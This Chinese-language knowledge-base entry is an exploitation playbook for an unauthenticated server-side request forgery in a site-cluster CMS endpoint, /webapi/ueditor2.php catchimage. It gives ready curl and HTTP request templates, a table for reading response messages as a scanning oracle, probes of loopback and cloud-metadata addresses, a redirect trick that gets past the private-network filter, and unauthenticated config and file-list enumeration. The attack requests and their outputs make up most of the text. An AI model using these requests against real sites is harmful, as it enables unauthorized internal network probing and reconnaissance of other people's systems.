# 站群 CMS /webapi/ueditor2.php — catchimage 零鉴权 SSRF（带类型反馈的 oracle）

## 0. 与同族接口的关系（先看这段，避免走错文件）

同一 `<TARGET_HOST>/webapi/` 下常见三份封装，行为完全不同：

| 文件 | 鉴权 | 可用动作 |
|---|---|---|
| `ueditor.php` | 站点码 s + t 准入；上传类动作有后台登录门 | 仅 `config`（实测 upload/list/catchimage 均 114B「登录超时」） |
| **`ueditor2.php`** | **只有 s + t 的非空校验，没有登录门** | **`catchimage` / `config` / `listimage` 全部可用** |
| `kindupload.php` | 无 | 未授权图片上传 |

**关键结论：在 `ueditor.php` 上得出的「catchimage 不可用」不能推广到 `ueditor2.php`。**
遇到站群 CMS 必须把两个文件名都打一遍，这是最容易漏的一步。

## 1. 前置条件

- 目标为 PHP 站群 / 企业站 CMS，存在 `/webapi/ueditor2.php`。
- **无需任何账号 / Cookie / Token**。
- `s` 与 `t` 必须非空；`s` 为站点码，实测接受任意串（本例 `asdadqweg`），`t` 任意（惯例 `ueditor`）。
- 必须直连：本机挂代理 / 代理池时 curl 加 `--noproxy '*'`；
  域名解析到 CDN 而源站另有时，用
  `--resolve <TARGET_HOST>:443:<ORIGIN_IP>` + `-H 'Host: <TARGET_HOST>'` 钉住源站，
  否则会拿到代理页或 CDN 伪页，产生假 200 / 假 502。
- 目标只接受 `http` / `https`，不支持 file / gopher / dict。

## 2. 请求模板

```bash
T=https://<TARGET_HOST>
R="--noproxy * --resolve <TARGET_HOST>:443:<ORIGIN_IP>"

curl -sk $R -H 'Host: <TARGET_HOST>' \
  --data 'source[]=<PROBE_URL>' \
  "$T/webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=catchimage"
```

- 方法必须是 POST，`Content-Type: application/x-www-form-urlencoded`，参数名必须是 `source[]`（数组）。
- 返回固定形如 `{"state":"<中文文案>","list":[]}`。

## 3. oracle 判据表（本条最值钱的部分）

| state 文案 | 含义 | 利用价值 |
|---|---|---|
| `链接contentType不正确` | **服务端已完成真实出站请求并取回响应**，仅因 content-type 不是图片而拒绝 | **SSRF 成立的直接证据**；配合响应耗时可用于端口/服务存活判断 |
| `链接不可用` | 连接失败 / 超时 / 目标拒绝 | 私网地址出现此文案 = 已绕过过滤并真的去连了 |
| `非法 IP` | 命中私网 / 保留地址过滤，或 DNS 解析失败 | 说明过滤存在但该地址没打出去 |
| `链接不是http链接` | scheme 非 http(s) | 协议面到此为止 |

> 判 SSRF 只需要一句：**对公网地址返回「contentType不正确」，或对私网地址返回「链接不可用」而不是「非法 IP」。**

## 4. 复现步骤（实测回显）

均带 `--noproxy '*'`、`--resolve <TARGET_HOST>:443:<ORIGIN_IP>`、`Host: <TARGET_HOST>`，零 Cookie。

```http
POST /webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=catchimage HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/x-www-form-urlencoded

source[]=http://example.com/
```
```http
HTTP/1.1 200 OK

{"state":"链接contentType不正确","list":[]}        # 约 0.9s，真实取回
```

```http
source[]=http://10.255.255.1/
→ {"state":"非法 IP","list":[]}                    # 私网过滤存在
```

```http
source[]=http://127.0.0.1:80/
→ {"state":"链接不可用","list":[]}                 # 0.29s；loopback 不在过滤名单，直接可探
```

```http
source[]=file:///etc/passwd
→ {"state":"链接不是http链接","list":[]}            # 协议受限
```

```http
source[]=http://100.100.100.200/latest/meta-data/
→ 挂起约 22s，无 JSON（云元数据地址未命中过滤但无路由）
# 169.254.169.254 同样超时
```

## 5. 绕过私网过滤：跟随 30x

过滤只检查**原始 URL 字符串**（以及首跳解析结果），并未在每次重定向后重新校验：

```http
source[]=http://httpbin.org/redirect-to?url=http://192.168.0.1/
→ {"state":"链接不可用","list":[]}                 # 不是「非法 IP」！
```

「链接不可用」而非「非法 IP」说明：请求已通过过滤 → 服务端跟随 302 → 向 `192.168.0.1` 发起连接 → 私网不可达而失败。
**即：任何可控的开放重定向（或自建 302 跳板）都能把 catchimage 导向任意内网地址/端口。**

配合 `source[]=http://127.0.0.1:<port>/` 本身就不受过滤，内网探测可直接用 loopback 或重定向两条路。

## 6. 配置面（同一文件，零鉴权）

```http
GET /webapi/ueditor2.php?s=<SITE_CODE>&t=ueditor&action=config HTTP/1.1
Host: <TARGET_HOST>
```
```http
HTTP/1.1 200 OK
Content-Type: application/json
（2624 字节）
```

从中可直接读到：
- `catcherActionName=catchimage` —— 确认 catchimage 的调用契约
- `catcherLocalDomain=["127.0.0.1","localhost","img.baidu.com"]` —— 本地域名白名单
- `fileAllowFiles=[".txt",".xml",".pdf",".zip",".apk",".swf",...]` 等扩展名白名单
- 上传/保存路径规则与站点码

`action=listimage` 同样零鉴权可读，可枚举全站已上传文件的真实路径（可作后续攻击面字典）。

## 7. 影响与边界（本部署实测）

- 成立：目标可被当作**出站 HTTP(S) 请求跳板**，对内网/公网服务做带类型反馈的探测；
  与纯盲 SSRF 相比，四种 state 文案 + 响应耗时能区分「取回成功 / 连接失败 / 被过滤 / 协议不对」，
  探测效率高，且不会产生大量日志噪音（一次请求一个 state）。
- 未成立（不要夸大）：容器 loopback 全部拒绝；云元数据 `100.100.100.200`、`169.254.169.254`
  无路由、22s 超时；协议仅 http(s)，无 gopher/redis/file 直打。**未取得任何内网数据**，
  故定级 medium，不要报成高危 RCE 链。
- 可升级点：若内网存在 HTTP 管理面/未授权 JSON 接口，此原语可直接打；若能拿到图片型响应
  并经 `list` 回显落盘，还可能间接读内容。

## 8. 常见失败原因

| 现象 | 原因 |
|---|---|
| 返回代理错误页 / 拦截页 / CDN 首页 | 没加 `--noproxy '*'`，或没 `--resolve` 到可用源站 |
| 14B `access deny!!!` | 这是 `ueditor.php` 的行为；`ueditor2.php` 缺 s/t 时同样不给跑，补 `s`、`t` |
| 114B `{"state":"登录超时，请刷新页面，再登录操作！"}` | 打错文件了（打的是 `ueditor.php` 的上传类动作），换 `ueditor2.php` |
| 全部 `非法 IP` | 目标确实是私网/DNS 失败；换公网 URL 验证能力，再用重定向绕过 |
| 常驻 `链接不可用` 且极快返回 | 目标端口没开或被本机拒绝，不代表 SSRF 不成立——换一个可达端口/公网 URL 对照 |
| 请求挂 20s+ 无 JSON | 打到了无路由地址（云元数据常见），属预期，别当服务异常 |

## 9. 关联知识

- 站群 `/webapi/ueditor.php` 的 config 泄露与「catchimage 被登录门挡住」的结论：本库 id=874。
  **本条是对它的边界修正：同一站群另开的 `ueditor2.php` 没有登录门。**
- 站群 `/webapi/kindupload.php` 未授权图片上传：本库 id=838。
- 原生 UEditor PHP 零鉴权面盲探（config / listimage / upload 目录存在性）：本库 id=382。